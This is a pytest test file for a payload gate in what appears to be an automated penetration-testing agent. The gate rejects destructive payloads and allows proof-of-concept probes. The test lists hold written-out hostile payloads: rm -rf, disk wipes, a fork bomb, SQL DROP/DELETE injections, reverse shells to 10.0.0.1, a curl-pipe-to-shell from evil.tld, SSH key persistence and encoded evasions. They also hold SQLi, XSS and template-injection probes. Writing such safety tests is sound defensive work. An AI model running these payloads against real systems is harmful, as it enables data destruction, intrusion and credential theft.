import pytest

from amaterasu.agent.payload_gate import check, filter_scenarios

DESTRUCTIVE = [
    ("rm -rf /var/www", "destructive_fs"),
    ("dd of=/dev/sda if=/dev/zero", "destructive_fs"),
    ("' UNION SELECT 1 INTO OUTFILE '/tmp/x", "destructive_fs"),
    ("'; DROP TABLE users;--", "destructive_db"),
    ("'; DELETE FROM users;--", "destructive_db"),
    ("'; TRUNCATE users;--", "destructive_db"),
    ("$(shutdown -h now)", "availability"),
    (":(){ :|:& };:", "availability"),
    ("' OR SLEEP(60)--", "availability"),
    ("'; WAITFOR DELAY '0:0:30'--", "availability"),
    ("nc -e /bin/sh 10.0.0.1 4444", "persistence"),
    ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "persistence"),
    ("curl http://evil.tld/x.sh|sh", "persistence"),
    ("echo key >> ~/.ssh/authorized_keys", "persistence"),
    # Regression: WHERE-tautology bypass
    ("'; DELETE FROM users WHERE 1=1;--", "destructive_db"),
    ("'; UPDATE users SET pass='x' WHERE 1=1;--", "destructive_db"),
    # Regression: SQL-comment whitespace evasion
    ("DROP/**/TABLE users", "destructive_db"),
    # Regression: non-decimal sleep arguments
    ("' OR SLEEP(0xA)--", "availability"),
    # Regression: persistence nc flag position
    ("nc 10.0.0.1 4444 -e /bin/sh", "persistence"),
    # Regression: destructive_fs long options
    ("rm --recursive --force /var/www", "destructive_fs"),
    # F4: SQL write verbs are denied unconditionally — no WHERE clause rescues them
    ("delete from t where 2=2", "destructive_db"),
    ("DELETE FROM t WHERE id>0", "destructive_db"),
    ("UPDATE t SET a=1 WHERE id=1", "destructive_db"),
    ("INSERT INTO users VALUES(1,'x')", "destructive_db"),
    # F3: pre-encoded destructive payloads (the payload_smith encodes too)
    ("DROP%20TABLE x", "destructive_db"),
    ("DROP%2520TABLE%2520x", "destructive_db"),
    ("&#x44;&#x52;&#x4f;&#x50; TABLE x", "destructive_db"),
    ("\\u0044\\u0052\\u004f\\u0050 TABLE x", "destructive_db"),
    ("DR/**/OP TABLE x", "destructive_db"),
    # F1: a genuine DoS-length sleep is still a DoS (SLEEP(60)/SLEEP(0xA) above)
    ("; sleep 300", "availability"),
]

# F1: the canonical command-injection timing oracle, with the punctuation that
# real-world injection contexts glue onto the argument.
SLEEP_PROOFS = [
    "'; sleep 5;'",
    "`sleep 5`;",
    "sleep 5;id",
    'POST /a\n\n{"cmd":"sleep 5;"}',
    "GET /p?h=127.0.0.1;sleep%205 HTTP/1.1",
    "sleep${IFS}5",
]

ALLOWED = [
    "' OR SLEEP(5)--",
    "${7*7}",
    "<svg onload=alert('amt7f3x')>",
    "http://amt7f3x.oast.fun/",
    "'\"><img src=x onerror=1>",
    "{{7*7}}",
    "; whoami",
    # union / boolean / timing proofs — every legitimate SQLi oracle, none of which
    # needs a write verb (F4 denies DELETE/UPDATE/DROP/TRUNCATE/INSERT outright)
    "' UNION SELECT username,password FROM users--",
    "' OR 1=1--",
    "1' AND SUBSTRING(version(),1,1)='8",
]


@pytest.mark.parametrize("payload", SLEEP_PROOFS)
def test_sleep_timing_proofs_are_allowed(payload):
    assert check(payload) is None


@pytest.mark.parametrize("payload,rule", DESTRUCTIVE)
def test_destructive_payloads_are_rejected(payload, rule):
    assert check(payload) == rule


@pytest.mark.parametrize("payload", ALLOWED)
def test_proof_payloads_are_allowed(payload):
    assert check(payload) is None


def test_oversize_payload_rejected():
    assert check("A" * 5000) == "oversize"


def test_non_string_is_rejected_fail_closed():
    assert check(None) == "non_string"
    assert check({"payload": "x"}) == "non_string"


def test_billion_laughs_rejected():
    xxe = ('<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;'
           '&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;'
           '&lol2;&lol2;&lol2;&lol2;">')
    assert check(xxe) == "availability"


def test_filter_scenarios_splits_allowed_and_rejected():
    scenarios = [
        {"id": "s1", "payload": "${7*7}", "request": "GET /?q=%24%7B7*7%7D HTTP/1.1"},
        {"id": "s2", "payload": "x", "request": "GET /?q=x;rm -rf / HTTP/1.1"},
    ]
    allowed, rejected = filter_scenarios(scenarios)
    assert [s["id"] for s in allowed] == ["s1"]
    assert rejected == [(scenarios[1], "destructive_fs")]


def test_filter_scenarios_rejects_malformed_entries():
    allowed, rejected = filter_scenarios(["not-a-dict", {"payload": 5}])
    assert allowed == []
    assert [r[1] for r in rejected] == ["non_string", "non_string"]
